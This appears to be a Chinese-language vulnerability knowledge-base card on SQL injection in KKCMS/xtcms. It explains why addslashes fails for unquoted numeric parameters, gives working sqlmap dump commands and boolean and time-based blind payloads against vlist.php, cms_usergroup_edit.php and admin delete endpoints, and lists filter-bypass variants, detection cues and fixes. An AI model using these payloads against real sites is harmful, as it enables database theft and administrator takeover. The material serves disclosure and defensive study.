---
id: web-generic-sqli-kkcms-numeric-cid-id-del-injection
title: KKCMS 数字型参数未加引号使 addslashes 失效：前台 vlist 的 c_id、后台会员组 id 与全后台删除 del 均可 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: kkcms-numeric-param-addslashes-bypass-sqli
tags:
- php
- kkcms
- sqli
- numeric-injection
- addslashes
- blind
- time-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1187
  verified_at: '2026-12-13T20:32:20+08:00'
  notes: 已对照原文全文与46张图核验：inc.php/library.php addslashes_deep 全局转义但数字型裸拼接（vlist.php c_id 图14、admin/login.php 双引号包裹反例图08/09、cms_usergroup_edit.php ug_id 图18）、id=1 and 1=1/1=2 差异（图16/17）、ascii(left(database(),1))=107 盲注（图20）、del=2 and sleep(5) 5.07s（图21）与 12 个删除文件（图22）均与原文一致；原文未标注版本号，affected_versions 留空正确。未验证点：未复跑；sqlmap 未在目标上重放。
url: /docs/web/generic/sqli/web-generic-sqli-kkcms-numeric-cid-id-del-injection/
draft: false
kb_aliases:
- KKCMS SQL 注入
- vlist.php cid 注入
- cms_usergroup_edit id 注入
- 后台 delete del sleep 注入
- 数字型注入 addslashes 无效
---

## 一句话结论

KKCMS/xtcms 在 `system/inc.php` 引入 `addslashes_deep` 对 GET/POST/COOKIE/REQUEST 统一加反斜杠，但多处 SQL 使用**数字型、未加引号包裹**的参数直接拼接：前台 `vlist.php?cid=` 拼进 `where c_pid='.$_GET['cid'].'`，后台 `cms_usergroup_edit.php?id=` 拼进 `where ug_id = '.$_GET['id'].'`，以及全后台 12 个文件的删除功能把 `$_GET['del']` 拼进 `delete ... where id = '...'`。addslashes 只转义引号，对不需要引号闭合的数字型注入完全无效：前台可直接 sqlmap dump，后台 id 可用布尔/ascii 盲注逐字符取值（证明库名首字母 k），删除点可用 `del=2 and sleep(5)` 时间盲注验证。

## 原理

- **addslashes 的防护边界**：`library.php` 中 `addslashes_deep` 在 `!get_magic_quotes_gpc()` 时对输入递归 `addslashes()`，只会把 `'`、`"`、`\`、NUL 前加反斜杠——它假设注入发生在**引号包裹的字符串上下文**里，攻击者必须闭合引号才能注入。若参数在 SQL 中直接以裸数字拼接（`where id = 1` 这种），输入的引号被转义也不影响语句结构，注入照样成立。
- **反例解释“后台登录万能密码失败”**：`admin/login.php` 的 `a_name`/`a_password` 被 `"..."` 双引号包裹后再拼接（`where m_name = "'.$a_name.'" and m_password = "'.md5($a_password).'"`），addslashes 转义了输入中的双引号，所以 `" or 1=1#` 之类的万能密码无效；这也说明同一套过滤对不同 SQL 上下文效果不同。
- **注入点一：前台 vlist.php 的 c_id**：`$result = mysql_query('select * from xtcms_vod_class where c_pid='.$_GET['cid'].' order by ...')`，c_id 为数字型且无引号、无 intval，`?cid=1%27` 即可让响应异常，sqlmap 可直接注入并 dump。
- **注入点二：后台会员组编辑 id**：`cms_usergroup_edit.php` 中 `$sql = "select * from xtcms_user_group where ug_id = '.$_GET['id'].'"`；`id=1 and 1=1` 页面正常、`id=1 and 1=2` 页面为空，sqlmap 因页面/参数处理判定“not injectable”时，可手工布尔盲注：`id=1 and ascii(left(database(),1))=107` 为真（库名首字母 k），说明注入成立。
- **注入点三：全后台删除功能 del**：`ad.php`、`ad_edit.php`、`admin.php`、`adwei.php` 等 12 个后台模型文件的删除逻辑都写作 `delete from ... where id = '.$_GET['del'].'`（`admin.php` 仅对 `del==1` 做“默认账户不能删除”判断），`del=2 and sleep(5)` 使请求耗时约 5 秒（原文用 `cms_usergroup.php?del=2%20and%20sleep(5)` 验证 5.07s），证明时间盲注可用。
- **危害**：前台注入可拖库（管理员表、会员表等）；后台注入可进一步读数据库名、表名并盲注取数据；数据库以高权限运行时还可结合 `into outfile`/`load_file` 等扩展。

## 触发条件

- 目标为 KKCMS/xtcms（文中审计版本为 2019-11 打包，未标注具体版本号，`affected_versions` 留空）。
- 前台 `vlist.php` 可未授权访问；后台注入点需要有效后台会话（管理员 Cookie），但删除/编辑功能通常任意后台账号可用。
- PHP 环境未启用 `magic_quotes_gpc`（现代 PHP 均已移除），即 addslashes 由 inc.php 手动执行——这正是数字型注入不受影响的前提。
- 目标未对参数做 `intval`/`prepare_int` 或参数化查询。

## 利用步骤

1. 前台确认：请求 `vlist.php?cid=1` 与 `cid=1%27` 对比响应差异；用 sqlmap：
   ```bash
   sqlmap -u "http://target/vlist.php?cid=1" -p cid --dump
   ```
2. 后台 id 注入：登录后台后请求 `cms_usergroup_edit.php?id=1 and 1=1` 与 `id=1 and 1=2` 对比页面内容（前者显示会员组，后者为空）；sqlmap 报 not injectable 时改手工盲注：
   ```text
   cms_usergroup_edit.php?id=1 and ascii(left(database(),1))=107   # 库名首字母 k
   cms_usergroup_edit.php?id=1 and ascii(substr((select ...),1,1))=...
   ```
3. 删除点时间盲注：`admin/cms_usergroup.php?del=2%20and%20sleep(5)`，若响应延迟约 5 秒则注入成立；用 `del=2 and if(ascii(...)=...,sleep(5),0)` 逐字符取数据。
4. 拿到数据库名/表名后 dump `xtcms_manager`（管理员表）等，结合后台功能或密码破解进一步接管。

## PoC

```bash
# 前台数字型注入（无需引号闭合）
sqlmap -u "http://target/vlist.php?cid=1" -p cid --dump

# 后台 id 布尔盲注（sqlmap 判定不可注入时手工验证）
GET /cms/kkcms/admin/cms_usergroup_edit.php?id=1 and 1=1 HTTP/1.1
GET /cms/kkcms/admin/cms_usergroup_edit.php?id=1 and 1=2 HTTP/1.1
GET /cms/kkcms/admin/cms_usergroup_edit.php?id=1 and ascii(left(database(),1))=107 HTTP/1.1
```

```text
# 后台删除点时间盲注
GET /cms/kkcms/admin/cms_usergroup.php?del=2%20and%20sleep(5) HTTP/1.1
-> 响应耗时约 5.07s
```

原文中 `id=1 and 1=1` 返回会员组编辑页、`id=1 and 1=2` 返回空白；`del` 注入的 5 秒延迟与库名首字母 k 均为实测结果。

## 变体与关联

- 变体：后台其余 11 个删除文件（广告、管理员、会员等）同构，`del` 参数均未整型化，可批量探测。
- 变体：若目标对 `and`/空格做过滤，可换 `&&`、`%09`、`/**/` 或时间函数（`sleep`/`benchmark`）。
- 关联：[[web-generic-sqli-beescms-admin-multi-point-numeric-delete-parent-injection]]（另一 CMS 的后台多点数字型删除注入）、[[web-generic-sqli-stripslashes-cancel-addslashes]]（addslashes 被抵消的另一种形态）、[[web-generic-sqli-addslashes-then-substr-truncation-quote-breakout]]（字符串上下文下绕过 addslashes 的思路，与本卡数字型“无需绕过”形成对照）。
- 边界：数字型注入依赖参数确实是裸拼接；一旦代码使用 `intval`/`(int)`/参数化即失效；MySQL 不支持堆叠多语句，注入以 UNION/布尔/时间盲注为主。

## 检测与防御

- 检测：`cid`/`id`/`del` 参数出现 `and`、`or`、`sleep(`、`ascii(`、`substr(` 等 SQL 关键字；同一 IP 对 vlist/后台删除接口的高频异常请求（sqlmap UA/载荷）；响应长度在 `and 1=1`/`and 1=2` 间跳变；删除接口请求耗时异常（sleep 盲注）。
- 防御：所有进入 SQL 的参数显式整型化（`intval`）或使用参数化/预处理语句；不要依赖 addslashes 作为安全边界；后台功能加 CSRF token 与权限校验；数据库使用最小权限账户，关闭 `FILE` 权限；部署 WAF 作为补充检测。
